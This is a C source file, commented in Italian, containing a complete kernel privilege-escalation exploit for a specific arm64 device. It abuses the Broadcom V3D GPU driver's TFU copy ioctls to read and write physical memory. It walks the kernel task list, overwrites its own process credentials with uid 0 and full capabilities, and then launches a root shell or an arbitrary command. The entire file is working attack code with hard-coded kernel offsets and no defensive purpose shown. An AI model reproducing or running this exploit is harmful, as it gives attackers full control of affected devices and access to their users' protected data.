// credpatch.c - uid=0 via TFU arbitrary kernel R/W. DTIW3930 brcmv3d, kernel 4.9.336 arm64.
// Cammina la task list da init_task, trova questo processo per comm (unico via prctl),
// legge task->cred, patcha uid/gid/...=0 e capabilities=CAP_FULL_SET. Poi exec shell.
//
// Offset confermati (RE + RAM live):
//   init_task phys = 0x413a5740 ; init_task VA = 0xffffff80095a5740
//   task.tasks (list_head) = +0x2e8 ; task.real_cred = +0x5a0 ; task.cred = +0x5a8 ; task.comm = +0x5b0
//   cred: usage+0x00 uid+0x04 gid+0x08 suid+0x0c sgid+0x10 euid+0x14 egid+0x18 fsuid+0x1c fsgid+0x20
//         securebits+0x24 cap_inheritable+0x28 cap_permitted+0x30 cap_effective+0x38 cap_bset+0x40 cap_ambient+0x48
//   VA->phys: linear (bit38=1) -> (VA & 0x3FFFFFFFFF)+0x40000000 ; kimage -> VA - 0xffffff7fc8200000
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>

#define GMEM_ALLOCATE 0xC0186441u
#define GMEM_MAP      0xC0106442u
#define CREATE_EXT    0xC0286443u
#define GEM_CLOSE     0x40086409u
#define SUBMIT_TFU    0x40106449u
#define WAIT_JOBS     0x4028644Bu

#define INIT_TASK_PHYS  0x413a5740ull
#define OFF_TASKS       0x2e8
#define OFF_REAL_CRED   0x5a0
#define OFF_CRED        0x5a8
#define OFF_COMM        0x5b0
#define KIMAGE_SUB      0xffffff7fc8200000ull
#define CAP_FULL        0x0000003fffffffffull
#define MYNAME          "pwn3dr00t1234"

static int fd; static uint32_t jobid=1;
static uint32_t ge, gn;          // GPU VA del BO esterno (pagina corrente) e del BO normale
static uint32_t cur_ext_handle=0;
static uint64_t cur_ext_page=~0ull;
static void *nb;                 // mapping del BO normale (una pagina)

static int alloc_bo(uint32_t sz,uint32_t*h,uint32_t*g){uint32_t al[6]={0};al[0]=sz;al[1]=2;int r=ioctl(fd,GMEM_ALLOCATE,al);*h=al[2];*g=al[3];return r<0?-errno:0;}
static void* map_bo(uint32_t h,uint32_t sz){uint32_t mp[4]={h,0,0,0};if(ioctl(fd,GMEM_MAP,mp))return MAP_FAILED;uint64_t o=*(uint64_t*)&mp[2];return mmap(0,sz,PROT_READ|PROT_WRITE,MAP_SHARED,fd,(off_t)o);}
static int create_ext(uint64_t phys,uint32_t sz,uint32_t*h,uint32_t*g){uint32_t we[10]={0};we[0]=(uint32_t)phys;we[1]=(uint32_t)(phys>>32);we[2]=sz;we[8]=dup(fd);int r=ioctl(fd,CREATE_EXT,we);*h=we[4];*g=we[5];return r<0?-errno:0;}

static int tfu_copy64(uint32_t sva,uint32_t dva){
    uint32_t d[68]={0}; d[0]=jobid++; d[2]=3; d[54]=(16u<<9); d[55]=sva; d[58]=8; d[60]=dva|(6u<<3); d[61]=(4u<<16)|4u;
    struct{uint32_t c,p;uint64_t ptr;}a; a.c=1;a.p=0;a.ptr=(uint64_t)(uintptr_t)d;
    int r=ioctl(fd,SUBMIT_TFU,&a);
    if(r==0){uint64_t j=jobid-1; struct{uint32_t n1,p1;uint64_t a1;uint32_t n2,p2;uint64_t a2;uint32_t p3,to;}w={0}; w.n1=1;w.a1=(uint64_t)(uintptr_t)&j;w.to=2000; ioctl(fd,WAIT_JOBS,&w);}
    usleep(12000); return r<0?-errno:0;
}

// garantisce che il BO esterno mappi la pagina che contiene 'phys'
static int ensure_ext_page(uint64_t phys){
    uint64_t page = phys & ~0xFFFull;
    if(page==cur_ext_page) return 0;
    if(cur_ext_handle){uint32_t ce[2]={cur_ext_handle,0}; ioctl(fd,GEM_CLOSE,ce); cur_ext_handle=0;}
    uint32_t he,g; if(create_ext(page,0x1000,&he,&g)) return -1;
    cur_ext_handle=he; ge=g; cur_ext_page=page; return 0;
}

// legge 'len' byte (<=64, contenuti in un blocco 64B) da phys in out
static int read_phys(uint64_t phys,void*out,uint32_t len){
    uint64_t blk = phys & ~0x3full;
    if(ensure_ext_page(blk)) return -1;
    uint32_t pgoff=(uint32_t)(blk & 0xFFF);
    memset(nb,0,64);
    if(tfu_copy64(ge+pgoff, gn)) return -1;
    memcpy(out,(char*)nb+(uint32_t)(phys-blk),len);
    return 0;
}
static uint64_t read_q(uint64_t phys){uint64_t v=0; read_phys(phys,&v,8); return v;}

// scrive un blocco 64B (RMW): legge blk, applica le modifiche già fatte in 'blk64', riscrive
static int write_blk64(uint64_t blk_phys,const unsigned char*blk64){
    if(ensure_ext_page(blk_phys)) return -1;
    uint32_t pgoff=(uint32_t)(blk_phys & 0xFFF);
    memcpy(nb,blk64,64);
    return tfu_copy64(gn, ge+pgoff);
}

static uint64_t va2phys(uint64_t va){
    if(va & (1ull<<38)) return (va & 0x3FFFFFFFFFull) + 0x40000000ull; // linear map
    return va - KIMAGE_SUB;                                            // kernel image
}

int main(int argc,char**argv){
    prctl(PR_SET_NAME,(unsigned long)MYNAME,0,0,0);
    printf("[*] pid=%d comm=%s uid=%d\n",getpid(),MYNAME,getuid());

    fd=open("/dev/dri/card0",O_RDWR); if(fd<0){perror("open");return 1;}
    uint32_t hn; if(alloc_bo(0x1000,&hn,&gn)){printf("alloc fail\n");return 1;}
    nb=map_bo(hn,0x1000); if(nb==MAP_FAILED){printf("map fail\n");return 1;}

    // Walk della task list da init_task
    uint64_t cur_phys = INIT_TASK_PHYS;
    uint64_t found_task = 0;
    char comm[17];
    for(int i=0;i<4000;i++){
        uint64_t next_va = read_q(cur_phys + OFF_TASKS);
        if(next_va==0){ printf("[!] next_va=0 a iter %d\n",i); break; }
        uint64_t next_task = va2phys(next_va) - OFF_TASKS;
        if(next_task == INIT_TASK_PHYS){ printf("[*] loop completo (%d task)\n",i); break; }
        memset(comm,0,sizeof comm);
        read_phys(next_task + OFF_COMM, comm, 16);
        if(strcmp(comm,MYNAME)==0){ found_task = next_task; printf("[+] trovato task @phys 0x%llx (iter %d)\n",(unsigned long long)next_task,i); break; }
        cur_phys = next_task;
    }
    if(!found_task){ printf("[!] task non trovato\n"); return 1; }

    // Leggi cred e real_cred
    uint64_t cred_va  = read_q(found_task + OFF_CRED);
    uint64_t rcred_va = read_q(found_task + OFF_REAL_CRED);
    printf("[*] cred VA=0x%llx  real_cred VA=0x%llx\n",(unsigned long long)cred_va,(unsigned long long)rcred_va);
    uint64_t cred_phys = va2phys(cred_va);
    printf("[*] cred phys=0x%llx\n",(unsigned long long)cred_phys);

    // Dump cred prima
    unsigned char b0[64], b1[64];
    read_phys(cred_phys, b0, 64);
    read_phys(cred_phys+64, b1, 64);
    uint32_t *u=(uint32_t*)b0;
    printf("[*] PRIMA: uid=%u gid=%u euid=%u egid=%u\n",u[1],u[2],u[5],u[6]);

    // Patch blocco 0: uid..fsgid (off 0x04..0x20) = 0 ; cap_permitted(0x30)/cap_effective(0x38)=FULL
    for(int o=0x04;o<=0x20;o+=4) *(uint32_t*)(b0+o)=0;
    *(uint64_t*)(b0+0x28)=CAP_FULL;  // cap_inheritable (facoltativo)
    *(uint64_t*)(b0+0x30)=CAP_FULL;  // cap_permitted
    *(uint64_t*)(b0+0x38)=CAP_FULL;  // cap_effective
    // Patch blocco 1: cap_bset(0x40)=FULL ; cap_ambient(0x48)=FULL
    *(uint64_t*)(b1+0x00)=CAP_FULL;  // cap_bset (0x40)
    *(uint64_t*)(b1+0x08)=CAP_FULL;  // cap_ambient (0x48)
    printf("[*] cred phys blocco0=0x%llx blocco1=0x%llx\n",(unsigned long long)cred_phys,(unsigned long long)(cred_phys+64));

    if(argc>1 && !strcmp(argv[1],"go")){
        printf(">>> SCRITTURA cred...\n");
        write_blk64(cred_phys,     b0);
        write_blk64(cred_phys+64,  b1);
        // se real_cred != cred, patcha anche quello
        if(rcred_va!=cred_va){
            uint64_t rp=va2phys(rcred_va);
            unsigned char r0[64],r1[64];
            read_phys(rp,r0,64); read_phys(rp+64,r1,64);
            for(int o=0x04;o<=0x20;o+=4) *(uint32_t*)(r0+o)=0;
            *(uint64_t*)(r0+0x28)=CAP_FULL;*(uint64_t*)(r0+0x30)=CAP_FULL;*(uint64_t*)(r0+0x38)=CAP_FULL;
            *(uint64_t*)(r1+0x00)=CAP_FULL;
            write_blk64(rp,r0); write_blk64(rp+64,r1);
            printf(">>> real_cred patchato\n");
        }
        // verifica
        printf("<<< DOPO (kernel): uid=%d gid=%d euid=%d egid=%d\n",getuid(),getgid(),geteuid(),getegid());
        // ri-leggi la cred dal kernel per conferma
        read_phys(cred_phys,b0,64);
        read_phys(cred_phys+64,b1,64);
        printf("<<< cred kernel: uid=%u gid=%u euid=%u egid=%u\n",
               *(uint32_t*)(b0+4),*(uint32_t*)(b0+8),*(uint32_t*)(b0+0x14),*(uint32_t*)(b0+0x18));
        printf("<<< caps kernel: inh=0x%llx prm=0x%llx eff=0x%llx bset=0x%llx amb=0x%llx\n",
               (unsigned long long)(*(uint64_t*)(b0+0x28)),(unsigned long long)(*(uint64_t*)(b0+0x30)),
               (unsigned long long)(*(uint64_t*)(b0+0x38)),(unsigned long long)(*(uint64_t*)(b1+0x00)),
               (unsigned long long)(*(uint64_t*)(b1+0x08)));
        // diagnostica: no_new_privs + lettura in-process di file root-only (usa cap_effective @0x38, cache line 0)
        int nnp=prctl(PR_GET_NO_NEW_PRIVS,0,0,0,0);
        printf("[*] no_new_privs=%d\n",nnp);
        int tf=open("/data/system/packages.list",O_RDONLY);
        printf("[*] open(packages.list) in-process: %s (errno=%d)\n", tf>=0?"OK":"FAIL", tf>=0?0:errno);
        if(tf>=0) close(tf);
        fflush(stdout);
        if(getuid()==0){
            printf("[+++] ROOT! uid=0\n"); fflush(stdout);
            // Cache eviction: le scritture TFU vanno in RAM via DMA, ma la CPU puo' avere
            // cap_bset/cap_ambient (cache line 1 della cred) stale. Thrashiamo la cache
            // cosi' l'execve rilegge cap_bset=FULL dalla RAM e concede caps piene.
            if(!(argc>2 && !strcmp(argv[2],"noflush"))){
                size_t N=24*1024*1024; volatile unsigned char*junk=malloc(N);
                if(junk){ for(size_t k=0;k<N;k+=64) junk[k]^=0xa5; for(size_t k=0;k<N;k+=64) junk[k]^=0xa5; }
            }
            if(argc>2 && !strcmp(argv[2],"sh")) execl("/system/bin/sh","sh",(char*)0);
            if(argc>3 && !strcmp(argv[2],"-c")) execl("/system/bin/sh","sh","-c",argv[3],(char*)0);
            if(argc>3 && !strcmp(argv[2],"noflush")) execl("/system/bin/sh","sh","-c",argv[3],(char*)0);
        }
    } else {
        printf("DRY-RUN. Aggiungi 'go' per scrivere.\n");
    }
    close(fd); return 0;
}
